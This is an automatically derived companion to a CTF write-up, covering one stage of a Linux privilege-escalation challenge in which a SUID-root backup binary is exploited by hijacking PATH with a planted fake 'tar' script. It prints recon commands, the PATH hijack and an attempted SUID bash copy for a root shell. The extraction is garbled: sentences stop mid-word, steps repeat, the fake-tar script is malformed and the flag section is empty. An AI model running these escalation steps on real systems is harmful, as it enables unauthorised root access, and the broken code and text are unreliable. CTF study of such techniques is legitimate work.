# Heavy is the Crown

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-79296D782F2A0F64`
> Repository: Gems52/deadface-ctf-2026-writeups
> Original path: writeups/privilege-escalation/heavy-is-the-crown.md
> Source: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/privilege-escalation/heavy-is-the-crown.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Part of a multi-stage privilege-escalation chain on a shared Linux box named charon. A low-privilege foothold as svc-deploy was already obtained, pivoted to the DEADFACE "second-in-command" account mort1cia (see Old Habits), and the goal of this stage is to go from mort1cia all the way to root and read the flag from root's home directory.

## Concept

Reproduce the documented solution for Heavy is the Crown and recover the flag.

## Objective

Reproduce the documented solution for Heavy is the Crown and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Step 1: Standard Linux privilege-escalation recon
- Step 2: Inspect the SUID binary
- Step 2: Inspect the SUID binary (command 2)
- Step 3: Build and plant a malicious "tar"

## Tools

strings, file

## Phases

### privilege_escalation: Step 1: Standard Linux privilege-escalation recon

Whenever a new Linux account is reached, the very first thing to check for is any program that runs with more privileges than the current user. The two classic things to look for: SUID binaries: programs that always run as their *owner* (often root), regardless of who launches them. Linux capabilities: a more fine-grained version of the same idea (e.g. a program allowed to change its own user ID without being fully root). This revealed a custom SUID-root binary: /usr/local/bin/charon-backup.

```bash
find / -perm -4000 -type f 2>/dev/null   # SUID binaries
getcap -r / 2>/dev/null                  # capabilities
```

**Expected:** revealed a custom SUID-root binary: /usr/local/bin/charon-backup.

### privilege_escalation: Step 2: Inspect the SUID binary

Since it is owned by root and has the SUID bit set, anything this program does happens with root's full permissions, even when a normal user runs it. This revealed the exact command the binary runs internally: The vulnerability: the program calls tar by its bare name, not by its full path (e.g. /usr/bin/tar). When a program does this, it relies on the shell's PATH environment variable to find which tar binary to actually run. If PATH can be controlled before the SUID program runs, it can be tric

```bash
strings /usr/local/bin/charon-backup | grep -iE "tar|cp|rsync|/bin/|/usr/|PATH"
```

**Expected:** revealed the exact command the binary runs internally: The vulnerability: the program calls tar by its bare name, not by its full path (e.

### privilege_escalation: Step 2: Inspect the SUID binary (command 2)

Since it is owned by root and has the SUID bit set, anything this program does happens with root's full permissions, even when a normal user runs it. This revealed the exact command the binary runs internally: The vulnerability: the program calls tar by its bare name, not by its full path (e.g. /usr/bin/tar). When a program does this, it relies on the shell's PATH environment variable to find which tar binary to actually run. If PATH can be controlled before the SUID program runs, it can be tric

```bash
tar czf /var/backups/charon-ops.tgz -C /opt ops
```

**Expected:** revealed the exact command the binary runs internally: The vulnerability: the program calls tar by its bare name, not by its full path (e.

### analysis: Step 3: Build and plant a malicious "tar"

Instead of first trying to spawn a root shell (which ran into trouble, see below), the final working payload goes straight for the goal: it copies the target flag into a file the low-privilege user can read afterwards.

```bash
mkdir -p /tmp/evil
cat > /tmp/evil/tar /dev/null
chmod 644 /tmp/loot.txt 2>/dev/null
ls -la /root/ >> /tmp/loot.txt 2>/dev/null
SCRIPT
chmod +x /tmp/evil/tar
```

### analysis: Step 4: Make the fake "tar" win the PATH race

Perform the documented Step 4: Make the fake "tar" win the PATH race step.

```bash
export PATH=/tmp/evil:$PATH
which tar
# -> /tmp/evil/tar (confirms the fake tar will be found first)
```

### privilege_escalation: Step 5: Trigger the SUID binary

Because of the hijacked PATH, when the SUID binary internally tries to run tar, it actually runs the planted script instead, with root's privileges, since the real binary is SUID-root. The script copies the protected flag file into a world-readable location.

```bash
/usr/local/bin/charon-backup
```

### privilege_escalation: A detour: why spawning a root shell didn't work here

The first attempt was the "classic" PATH-hijack payload: copy /bin/bash somewhere and set the SUID bit on the copy, to get an interactive root shell: This technically ran, but id still showed the original (low-privilege) user. The reason turned out to be that /tmp and /dev/shm on this box were mounted with the nosuid option (verified with mount | grep nosuid), a standard Linux hardening measure that makes the kernel silently ignore the SUID bit for any binary stored on those filesystems, specifi

```bash
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
/tmp/rootbash -p
```

**Expected:** showed the original (low-privilege) user.

### analysis: Step 6: Read the loot

Perform the documented Step 6: Read the loot step.

```bash
cat /tmp/loot.txt
```

**Expected:** total 16
drwx------ 1 root root 4096 ... .
drwxr-xr-x 1 root root 4096 ... ..
-r-------- 1 root root 34   ... flag.txt
-r-------- 1 root root 205  ... kingmaker.txt

### flag_recovery: Flag

← Back to index

Documented artifact:

## Source

- Repository: `Gems52/deadface-ctf-2026-writeups`
- Path: `writeups/privilege-escalation/heavy-is-the-crown.md`
- Commit: `ea9f891a7b86244656e60ddbad81cf3c8d8fe231`
- URL: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/privilege-escalation/heavy-is-the-crown.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
